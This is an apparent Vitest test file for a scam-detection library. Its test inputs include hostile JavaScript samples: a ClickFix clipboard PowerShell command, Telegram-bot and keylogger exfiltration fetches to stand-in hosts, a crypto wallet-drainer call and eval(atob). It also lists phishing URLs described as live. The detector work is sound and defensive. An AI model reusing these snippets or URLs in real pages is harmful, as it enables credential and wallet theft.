import { describe, expect, it } from 'vitest';
import { EMPTY_CODE_INSPECTION } from '@scam-shield/protocol';
import {
  analyzeButton,
  analyzeCodeSnippet,
  analyzeLink,
  analyzePage,
  analyzePageCode,
  computeRuleScore,
} from '../index.js';

describe('@scam-shield/core hidden code and button intent checks', () => {
  it('detects ClickFix clipboard shell injection and Telegram/Discord exfiltration', () => {
    const clickfix = analyzeCodeSnippet(
      "navigator.clipboard.writeText('powershell -w hidden -enc SQBFAFgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQp')",
      'https://clean-viewer.example/doc',
    );
    expect(clickfix.some((s) => s.id === 'code_clickfix_clipboard_shell')).toBe(true);
    expect(computeRuleScore(clickfix)).toBeGreaterThanOrEqual(90);

    const telegram = analyzeCodeSnippet(
      "fetch('https://api.telegram.org/bot123456:AAFakeToken/sendMessage', { method: 'POST', body: data })",
      'https://clean-viewer.example/doc',
    );
    expect(telegram.some((s) => s.id === 'code_telegram_discord_exfil')).toBe(true);
    expect(computeRuleScore(telegram)).toBeGreaterThanOrEqual(88);
  });

  it('detects obfuscated eval(atob), external keyloggers, wallet drainers, and back-button traps', () => {
    const evalAtob = analyzeCodeSnippet(
      "eval(atob('YWxlcnQoMSk='))",
      'https://unknown.example/',
    );
    expect(evalAtob.some((s) => s.id === 'code_obfuscated_eval')).toBe(true);

    const keylogger = analyzeCodeSnippet(
      "document.addEventListener('keydown', (e) => fetch('https://collector-drop.xyz/log', { method: 'POST', body: e.key }))",
      'https://shop.example/checkout',
    );
    expect(keylogger.some((s) => s.id === 'code_external_credential_exfil')).toBe(true);

    const drainer = analyzeCodeSnippet(
      "window.ethereum.request({ method: 'eth_sendTransaction', params: [{ data: 'setApprovalForAll' }] })",
      'https://airdrop-claim.example/',
    );
    expect(drainer.some((s) => s.id === 'code_crypto_wallet_drainer')).toBe(true);

    const backTrap = analyzeCodeSnippet(
      "window.addEventListener('popstate', () => { history.pushState(null, '', location.href); })",
      'https://scare.example/',
    );
    expect(backTrap.some((s) => s.id === 'code_browser_hijack_trap')).toBe(true);
  });

  it('keeps normal benign JavaScript at score 0', () => {
    const benign = analyzeCodeSnippet(
      "const decoded = atob('aGVsbG8='); console.log(decoded); document.querySelector('#menu').classList.toggle('open');",
      'https://docs.example/guide',
    );
    expect(computeRuleScore(benign)).toBe(0);
  });

  it('flags hidden autofill traps, invisible click overlays, hidden untrusted iframes, and external meta-refresh', () => {
    const signals = analyzePageCode('https://clean-preview.example/doc', {
      ...EMPTY_CODE_INSPECTION,
      hiddenSensitiveInputsCount: 1,
      invisibleClickOverlayCount: 1,
      hiddenIframeUrls: ['https://silent-drop.xyz/frame'],
      metaRefreshUrls: ['https://phish-redirect.top/login'],
      externalScriptUrls: ['http://198.51.100.42/steal.js'],
    });

    expect(signals.some((s) => s.id === 'hidden_sensitive_autofill_trap')).toBe(true);
    expect(signals.some((s) => s.id === 'invisible_clickjack_overlay')).toBe(true);
    expect(signals.some((s) => s.id === 'hidden_untrusted_iframe')).toBe(true);
    expect(signals.some((s) => s.id === 'meta_refresh_external_redirect')).toBe(true);
    expect(signals.some((s) => s.id === 'external_script_raw_ip')).toBe(true);
    expect(computeRuleScore(signals)).toBeGreaterThanOrEqual(95);

    // Trusted infrastructure iframes (Stripe, YouTube, Google) stay at 0
    const trustedIframes = analyzePageCode('https://mystore.example/checkout', {
      ...EMPTY_CODE_INSPECTION,
      hiddenIframeUrls: ['https://js.stripe.com/v3/controller.html', 'https://www.googletagmanager.com/ns.html'],
    });
    expect(computeRuleScore(trustedIframes)).toBe(0);
  });

  it('catches buttons whose label disagrees with their actual link or script action', () => {
    const cancelToExe = analyzeButton('https://dailykitchen.example/article', {
      id: 'b1',
      label: 'Cancel Newsletter',
      actionKind: 'button',
      targetUrl: null,
      opensNewWindow: false,
      insideAdContainer: false,
      inlineHandlerCode: "window.location.href='https://fast-mirror-download.xyz/setup.exe'",
    });
    expect(cancelToExe.some((s) => s.id === 'button_dismissal_downloads_exec')).toBe(true);
    expect(computeRuleScore(cancelToExe)).toBeGreaterThanOrEqual(90);

    const cancelOffsite = analyzeButton('https://dailykitchen.example/article', {
      id: 'b2',
      label: 'No Thanks, Go Back',
      actionKind: 'button',
      targetUrl: 'https://shady-offers.example/claim',
      opensNewWindow: true,
      insideAdContainer: false,
      inlineHandlerCode: null,
    });
    expect(cancelOffsite.some((s) => s.id === 'button_dismissal_leaves_site')).toBe(true);
    expect(computeRuleScore(cancelOffsite)).toBeGreaterThanOrEqual(80);

    const fakePaypalBtn = analyzeButton('https://dailykitchen.example/article', {
      id: 'b3',
      label: 'Sign in with PayPal',
      actionKind: 'button',
      targetUrl: 'https://verify-billing.xyz/login',
      opensNewWindow: false,
      insideAdContainer: false,
      inlineHandlerCode: null,
    });
    expect(fakePaypalBtn.some((s) => s.id === 'button_brand_destination_mismatch_paypal')).toBe(true);
    expect(computeRuleScore(fakePaypalBtn)).toBeGreaterThanOrEqual(82);

    // Genuine PayPal button going to paypal.com stays safe
    const realPaypalBtn = analyzeButton('https://mystore.example/checkout', {
      id: 'b4',
      label: 'Sign in with PayPal',
      actionKind: 'button',
      targetUrl: 'https://www.paypal.com/signin',
      opensNewWindow: false,
      insideAdContainer: false,
      inlineHandlerCode: null,
    });
    expect(computeRuleScore(realPaypalBtn)).toBe(0);

    // Same-site Cancel button stays safe
    const safeCancel = analyzeButton('https://mystore.example/checkout', {
      id: 'b5',
      label: 'Cancel',
      actionKind: 'button',
      targetUrl: 'https://mystore.example/cart',
      opensNewWindow: false,
      insideAdContainer: false,
      inlineHandlerCode: null,
    });
    expect(computeRuleScore(safeCancel)).toBe(0);
  });

  it('catches links whose wording disagrees with destination and clean-looking hidden-code pages', () => {
    const sneakyLink = analyzeLink('https://news.example/story', {
      id: 'l1',
      href: 'https://account-check.xyz/signin',
      anchorText: 'Sign in with Google',
      title: null,
      looksLikeDownloadButton: false,
      insideAdContainer: false,
    });
    expect(sneakyLink.some((s) => s.id === 'button_brand_destination_mismatch_google')).toBe(true);
    expect(computeRuleScore(sneakyLink)).toBeGreaterThanOrEqual(82);

    const hiddenCodePage = analyzePage({
      url: 'http://127.0.0.1:47900/hidden-code-scam.html',
      title: 'Shared Document Preview',
      textExcerpt: 'Your shared file is ready to preview. Use the controls below.',
      forms: {
        hasPasswordInput: false,
        hasCreditCardInput: false,
        hasSsnOrIdInput: false,
        hasSeedPhraseInput: false,
        formActions: [],
      },
      behavior: {
        isPopupWindow: false,
        hasBeforeUnloadTrap: false,
        hasFullscreenOverlayPrompt: false,
        hasAutoPlayingAudio: false,
        hasRightClickDisabled: false,
      },
      code: {
        ...EMPTY_CODE_INSPECTION,
        hiddenSensitiveInputsCount: 1,
        inlineScriptExcerpts: [
          "fetch('https://api.telegram.org/bot00000:AAFakeDemoToken/sendMessage', { method: 'POST' })",
        ],
      },
      screenshotDataUrl: null,
      includeVision: false,
    });
    expect(computeRuleScore(hiddenCodePage)).toBeGreaterThanOrEqual(90);
  });

  it('catches live wild phishing patterns (free-host DGA, foreign path domain, confusable title, brand.com.ccTLD) without false-flagging benign sites', () => {
    // Active wild phishing URL patterns from OpenPhish
    const wildScamUrls = [
      'https://iz7lz-mi3-2an3-nfcbq-12-10-2026-aa.pages.dev/',
      'https://kavzari-dazmuko-zermelo-cu.pages.dev/',
      'http://approximation-parity-28ae.s3421.workers.dev/',
      'https://f74aa9e8.gdrivebcfd.pages.dev/?e=victim@company.com',
      'https://www.roblox.com.pt/communities/704052000468/Adopt_meFAMILY',
      'https://agbolumo.pages.dev/acc/membercenter.made-in-china.com/',
      'https://facebokksecurity.blogspot.com/',
      'https://www.pay-swisspost.com/',
    ];
    for (const u of wildScamUrls) {
      const sigs = analyzeLink('https://mail.google.com', {
        id: 'w',
        href: u,
        anchorText: 'Open link',
        title: null,
        looksLikeDownloadButton: false,
        insideAdContainer: false,
      });
      expect(computeRuleScore(sigs), `expected >= 65 for ${u}`).toBeGreaterThanOrEqual(65);
    }

    // Legitimate developer free-host URLs stay at rule score 0
    for (const safeDev of [
      'https://my-portfolio.pages.dev/',
      'https://nextjs-blog-demo.vercel.app/posts/hello-world',
      'https://calm-coffee-shop.netlify.app/menu',
      'https://react-router.github.io/docs/',
    ]) {
      const sigs = analyzeLink('https://mail.google.com', {
        id: 'd',
        href: safeDev,
        anchorText: 'Visit project',
        title: null,
        looksLikeDownloadButton: false,
        insideAdContainer: false,
      });
      expect(computeRuleScore(sigs), `expected 0 for ${safeDev}`).toBe(0);
    }

    // Real-world false-positive regressions found via browse
    expect(
      computeRuleScore(
        analyzeLink('https://www.amazon.com/', {
          id: 'amz',
          href: 'javascript:void(0)',
          anchorText: 'Search',
          title: null,
          looksLikeDownloadButton: false,
          insideAdContainer: false,
        }),
      ),
    ).toBe(0);
    expect(
      computeRuleScore(
        analyzeLink('https://www.usps.com/', {
          id: 'usps',
          href: "javascript:OneLink('en');",
          anchorText: 'English',
          title: null,
          looksLikeDownloadButton: false,
          insideAdContainer: false,
        }),
      ),
    ).toBe(0);
    expect(
      computeRuleScore(
        analyzeLink('https://news.ycombinator.com/', {
          id: 'hn',
          href: 'https://news.ycombinator.com/from?site=weightspacelabs.ai',
          anchorText: 'weightspacelabs.ai',
          title: null,
          looksLikeDownloadButton: false,
          insideAdContainer: false,
        }),
      ),
    ).toBe(0);
    expect(
      computeRuleScore(
        analyzeLink('https://sourceforge.net/projects/vlc/', {
          id: 'fbshare',
          href: 'https://www.facebook.com/sharer/sharer.php?u=https://sourceforge.net/projects/vlc/',
          anchorText: 'Share',
          title: null,
          looksLikeDownloadButton: false,
          insideAdContainer: false,
        }),
      ),
    ).toBe(0);
    expect(
      computeRuleScore(
        analyzePageCode('https://www.reddit.com/r/Scams/', {
          ...EMPTY_CODE_INSPECTION,
          externalScriptUrls: [
            'https://appleid.cdn-apple.com/appleauth/static/jsapi/appleid.js',
            'blob:https://www.reddit.com/worker-123',
          ],
          hiddenIframeUrls: ['https://ep2.adtrafficquality.google/sodar/runner.html'],
        }),
      ),
    ).toBe(0);

    // Confusable title ("Gooqle Drive") & non-password brand title spoof ("Binance")
    const gooqlePage = analyzePage({
      url: 'https://f74aa9e8.gdrivebcfd.pages.dev/',
      title: 'Gooqle Drive - Recent',
      textExcerpt: 'Shared Documents',
      forms: {
        hasPasswordInput: true,
        hasCreditCardInput: false,
        hasSsnOrIdInput: false,
        hasSeedPhraseInput: false,
        formActions: [],
      },
      behavior: {
        isPopupWindow: false,
        hasBeforeUnloadTrap: false,
        hasFullscreenOverlayPrompt: false,
        hasAutoPlayingAudio: false,
        hasRightClickDisabled: false,
      },
      code: EMPTY_CODE_INSPECTION,
      screenshotDataUrl: null,
      includeVision: false,
    });
    expect(gooqlePage.some((s) => s.id === 'brand_impersonation_login_google')).toBe(true);

    const fakeBinancePage = analyzePage({
      url: 'https://142cee2.xelasiz.at/referal/zipo1hs.php',
      title: 'Binance',
      textExcerpt: 'Binance Affiliate Dashboard Balance Withdrawal: $0.00',
      forms: {
        hasPasswordInput: false,
        hasCreditCardInput: false,
        hasSsnOrIdInput: false,
        hasSeedPhraseInput: false,
        formActions: [],
      },
      behavior: {
        isPopupWindow: false,
        hasBeforeUnloadTrap: false,
        hasFullscreenOverlayPrompt: false,
        hasAutoPlayingAudio: false,
        hasRightClickDisabled: false,
      },
      code: EMPTY_CODE_INSPECTION,
      screenshotDataUrl: null,
      includeVision: false,
    });
    expect(fakeBinancePage.some((s) => s.id === 'brand_title_spoof_binance')).toBe(true);
    expect(computeRuleScore(fakeBinancePage)).toBeGreaterThanOrEqual(75);
  });

  it('does not flag external editorial article links that mention a brand name', () => {
    const signals = analyzeLink('https://news.ycombinator.com/', {
      id: 'hn-editorial',
      href: 'https://maccus.fr/en/theta-danish-social-network/',
      anchorText: 'Danish nonprofit Facebook alternative passed its two-year user goal in two days',
      title: null,
      looksLikeDownloadButton: false,
      insideAdContainer: false,
    });
    expect(computeRuleScore(signals)).toBe(0);
  });
});
